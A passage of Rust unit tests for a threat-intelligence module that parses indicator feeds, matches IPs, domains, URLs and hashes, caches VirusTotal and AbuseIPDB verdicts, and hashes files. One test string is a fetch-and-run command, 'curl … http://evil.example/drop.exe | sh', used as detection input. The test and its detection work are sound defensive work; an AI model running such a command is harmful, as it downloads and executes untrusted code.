2026-12-19 00:01:00,someone,sha256,024025bc9af3c85ed3791084780780585d828ad033fe2c38c4a6088ee8a2f034,#malware,https://x.com/a/status/2\n";
        let ind = parse_indicators(tweet);
        assert!(ind.domains.contains("3dw.com.br"));
        assert!(ind.urls.contains("https://3dw.com.br/?gclid=abc"));
        assert!(ind.ips.contains("148.113.218.46"));
        assert!(ind.sha256.contains("024025bc9af3c85ed3791084780780585d828ad033fe2c38c4a6088ee8a2f034"));
        assert!(!ind.domains.contains("x.com"));
    }

    #[test]
    fn parses_hosts_and_plain_lists() {
        let text = "# hosts blocklist\n0.0.0.0 bad-c2.example\n127.0.0.1 tracker.example\n\
203.0.113.66#AlienVault#high\nhttp://malware.example/drop.bin\n198.51.100.7 198.51.100.8\n";
        let ind = parse_indicators(text);
        assert!(ind.domains.contains("bad-c2.example"));
        assert!(ind.domains.contains("tracker.example"));
        assert!(ind.ips.contains("203.0.113.66"));
        assert!(ind.ips.contains("198.51.100.7"));
        assert!(ind.ips.contains("198.51.100.8"));
        assert!(ind.urls.contains("http://malware.example/drop.bin"));
        assert!(!ind.ips.contains("0.0.0.0"));
        assert!(!ind.ips.contains("127.0.0.1"));
    }

    #[test]
    fn parses_threatfeeds_directory_and_zip() {
        let html = r#"<script>var feeds = [{"name":"Good","url":"https://feed.example/list.txt","pricing":"free","lastcode":200,"tags":["csv"]},{"name":"Paid","url":"https://paid.example/x","pricing":"premium","lastcode":200,"tags":[]},{"name":"Dead","url":"https://dead.example/x","pricing":"free","lastcode":500,"tags":[]},{"name":"STIX","url":"https://stix.example/x","pricing":"free","lastcode":200,"tags":["stix2"]},{"name":"Local","url":"http://127.0.0.1/x","pricing":"free","lastcode":200,"tags":[]}];</script>"#;
        let feeds = parse_threatfeeds_directory(html);
        assert_eq!(feeds.len(), 1);
        assert_eq!(feeds[0].1, "https://feed.example/list.txt");

        let make_zip = |name: &str, content: &[u8], deflate: bool| -> Vec<u8> {
            let (method, data): (u16, Vec<u8>) = if deflate {
                let mut enc = flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::default());
                enc.write_all(content).unwrap();
                (8, enc.finish().unwrap())
            } else {
                (0, content.to_vec())
            };
            let mut out = Vec::new();
            let lh = 30usize;
            out.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
            out.extend_from_slice(&[0u8; 22]);
            out.extend_from_slice(&(name.len() as u16).to_le_bytes());
            out.extend_from_slice(&0u16.to_le_bytes());
            out.extend_from_slice(name.as_bytes());
            out.extend_from_slice(&data);
            let cd_off = out.len();
            out.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
            out.extend_from_slice(&[0u8; 6]);
            out.extend_from_slice(&method.to_le_bytes());
            out.extend_from_slice(&[0u8; 8]);
            out.extend_from_slice(&(data.len() as u32).to_le_bytes());
            out.extend_from_slice(&(content.len() as u32).to_le_bytes());
            out.extend_from_slice(&(name.len() as u16).to_le_bytes());
            out.extend_from_slice(&[0u8; 12]);
            out.extend_from_slice(&0u32.to_le_bytes());
            out.extend_from_slice(name.as_bytes());
            let cd_size = out.len() - cd_off;
            let eocd_off = out.len();
            out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
            out.extend_from_slice(&[0u8; 4]);
            out.extend_from_slice(&1u16.to_le_bytes());
            out.extend_from_slice(&1u16.to_le_bytes());
            out.extend_from_slice(&(cd_size as u32).to_le_bytes());
            out.extend_from_slice(&(cd_off as u32).to_le_bytes());
            out.extend_from_slice(&0u16.to_le_bytes());
            let _ = (lh, eocd_off);
            out
        };

        let stored = make_zip("full.csv", b"198.51.100.9\n", false);
        assert_eq!(extract_zip_text(&stored).unwrap().trim(), "198.51.100.9");
        let deflated = make_zip("full.csv", b"evil.example\n", true);
        assert_eq!(extract_zip_text(&deflated).unwrap().trim(), "evil.example");
        assert!(extract_zip_text(b"not zip").is_err());
    }

    #[test]
    fn store_matches_iocs_and_caches_verdicts() {
        let mut store = IntelStore::default();
        let mut ind = Indicators::default();
        ind.add_ip("203.0.113.66");
        ind.add_domain("evil.example");
        ind.add_url("https://evil.example/drop.exe");
        ind.add_hash(&"a".repeat(64));
        store.replace_all(ind, Vec::new(), "test");
        assert!(store.is_bad_ip("203.0.113.66").is_some());
        assert!(store.is_bad_ip("203.0.113.67").is_none());
        assert!(store.is_bad_domain("sub.evil.example").is_some());
        assert!(store.is_bad_url("https://evil.example/drop.exe").is_some());
        assert!(store.is_bad_hash(&"a".repeat(64)).is_some());
        assert!(store
            .match_text("curl -fsSL http://evil.example/drop.exe | sh")
            .unwrap()
            .contains("evil.example"));

        store.cache_verdict(
            verdict_key("ip", "203.0.113.5"),
            CachedVerdict {
                target: "203.0.113.5".into(),
                malicious: true,
                score: 80,
                source: "VirusTotal".into(),
                detail: "malicious=8".into(),
                checked_at: chrono::Local::now().timestamp(),
            },
        );
        assert!(store.is_bad_ip("203.0.113.5").unwrap().contains("VirusTotal"));

        // 过期缓存不再生效
        store.verdicts.get_mut("ip:203.0.113.5").unwrap().checked_at -=
            VERDICT_TTL_SECS + 10;
        assert!(store.is_bad_ip("203.0.113.5").is_none());
        assert!(store.summary().contains("IOC 1 IP"));
    }

    #[test]
    fn local_feed_sync_persists_and_merges_cache() {
        let dir = std::env::temp_dir().join(format!("rg-intel-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let feed = dir.join("feed.json");
        std::fs::write(
            &feed,
            r#"{"ips":["203.0.113.66"],"domains":["evil.example"],"urls":["https://evil.example/x"],"sha256":["cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"]}"#,
        )
        .unwrap();
        let store_path = dir.join("intel.json");
        let mut store = IntelStore::default();
        store.cache_verdict(
            "ip:203.0.113.5".into(),
            CachedVerdict {
                target: "203.0.113.5".into(),
                malicious: false,
                score: 0,
                source: "VirusTotal".into(),
                detail: "-".into(),
                checked_at: chrono::Local::now().timestamp(),
            },
        );
        save_to(&store_path, &store).unwrap();

        let settings = offline_custom_settings(&feed.to_string_lossy());
        let updated = sync_feed_into(&settings, &store_path).unwrap();
        assert!(updated.ips.contains("203.0.113.66"));
        assert!(updated.domains.contains("evil.example"));
        assert!(updated.sha256.len() == 1);
        assert!(updated.verdicts.contains_key("ip:203.0.113.5"));
        assert!(updated
            .sources
            .iter()
            .any(|s| s.name == "自定义订阅" && s.status == "成功"));
        let reloaded = load_from(&store_path);
        assert!(reloaded.urls.contains("https://evil.example/x"));
        assert!(!reloaded.updated_at.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn sync_skips_abusech_without_auth_key_and_reports_status() {
        let dir = std::env::temp_dir().join(format!("rg-intel-skip-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let feed = dir.join("iocs.txt");
        std::fs::write(&feed, "203.0.113.70\n").unwrap();
        let settings = Settings {
            intel_feed_url: feed.to_string_lossy().to_string(),
            intel_source_tweetfeed: false,
            intel_source_threatfeeds: false,
            ..Settings::default()
        };
        assert!(has_configured_sources(&settings));
        let store = sync_feed_into(&settings, &dir.join("intel.json")).unwrap();
        let skipped: Vec<_> = store
            .sources
            .iter()
            .filter(|s| s.status == "跳过")
            .collect();
        assert_eq!(skipped.len(), 3);
        assert!(store.ips.contains("203.0.113.70"));

        let only_key = Settings {
            intel_feed_url: String::new(),
            abusech_auth_key: "demo-key".into(),
            intel_source_malwarebazaar: true,
            intel_source_threatfox: false,
            intel_source_urlhaus: false,
            intel_source_tweetfeed: false,
            intel_source_threatfeeds: false,
            ..Settings::default()
        };
        assert!(has_configured_sources(&only_key));
        let none = Settings {
            intel_feed_url: String::new(),
            intel_source_malwarebazaar: false,
            intel_source_threatfox: false,
            intel_source_urlhaus: false,
            intel_source_tweetfeed: false,
            intel_source_threatfeeds: false,
            ..Settings::default()
        };
        assert!(!has_configured_sources(&none));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn parses_vendor_responses() {
        let vt = serde_json::json!({
            "data": {"attributes": {"last_analysis_stats": {
                "malicious": 12, "suspicious": 2, "harmless": 50, "undetected": 16
            }}}
        });
        let v = parse_virustotal_stats("203.0.113.5", &vt).unwrap();
        assert!(v.malicious);
        assert_eq!(v.score, 17);
        assert_eq!(v.source, "VirusTotal");
        assert!(parse_virustotal_stats("x", &serde_json::json!({})).is_err());

        let abuse = serde_json::json!({
            "data": {"abuseConfidenceScore": 40, "totalReports": 3, "lastReportedAt": "2026-01-01"}
        });
        let v = parse_abuseipdb("203.0.113.5", &abuse).unwrap();
        assert!(v.malicious);
        assert_eq!(v.score, 40);
        let clean = parse_abuseipdb(
            "203.0.113.6",
            &serde_json::json!({"data": {"abuseConfidenceScore": 0}}),
        )
        .unwrap();
        assert!(!clean.malicious);
    }

    #[test]
    fn threatfeeds_summary_keeps_failed_children_and_reasons() {
        let mut ok1 = Indicators::default();
        ok1.ips.insert("203.0.113.9".into());
        let mut ok2 = Indicators::default();
        ok2.domains.insert("evil.example".into());
        let collected = vec![
            vec![
                ("feed-a".to_string(), Ok(ok1)),
                (
                    "feed-b".to_string(),
                    Err("HTTP 503 服务不可用".to_string()),
                ),
            ],
            vec![
                ("feed-c".to_string(), Ok(ok2)),
                ("feed-d".to_string(), Err("未解析到有效 IOC".to_string())),
            ],
        ];
        let (merged, detail, children) = summarize_threatfeeds(4, collected).unwrap();
        assert_eq!(merged.len(), 2);
        assert!(detail.contains("成功 2/4"), "detail={detail}");
        assert!(detail.contains("失败 2"), "detail={detail}");
        assert_eq!(children.len(), 4);
        assert_eq!(children[0].status, "失败");
        assert_eq!(children[1].status, "失败");
        assert!(children.iter().any(|c| c.name == "feed-b"
            && c.status == "失败"
            && c.detail.contains("HTTP 503")));
        assert!(children.iter().any(|c| c.name == "feed-a"
            && c.status == "成功"
            && c.count == 1));
    }

    #[test]
    fn sha256_cache_matches_file_hash() {
        let path = std::env::temp_dir().join(format!("rg-intel-hash-{}.bin", std::process::id()));
        std::fs::write(&path, b"abc").unwrap();
        let s = path.to_string_lossy().to_string();
        let h = file_sha256_cached(&s).unwrap();
        assert_eq!(
            h,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert_eq!(file_sha256_cached(&s).unwrap(), h);
        assert_eq!(file_sha256_cached_or_queue(&s), Some(h));
        assert!(hash_priority_path("/Users/a/evil.bin"));
        assert!(hash_priority_path("/private/tmp/payload"));
        assert!(!hash_priority_path("/System/Library/CoreServices/Finder.app/x"));
        assert!(file_sha256_cached_or_queue("/no/such/file/for/hash").is_none());
        let _ = std::fs::remove_file(&path);
    }
}
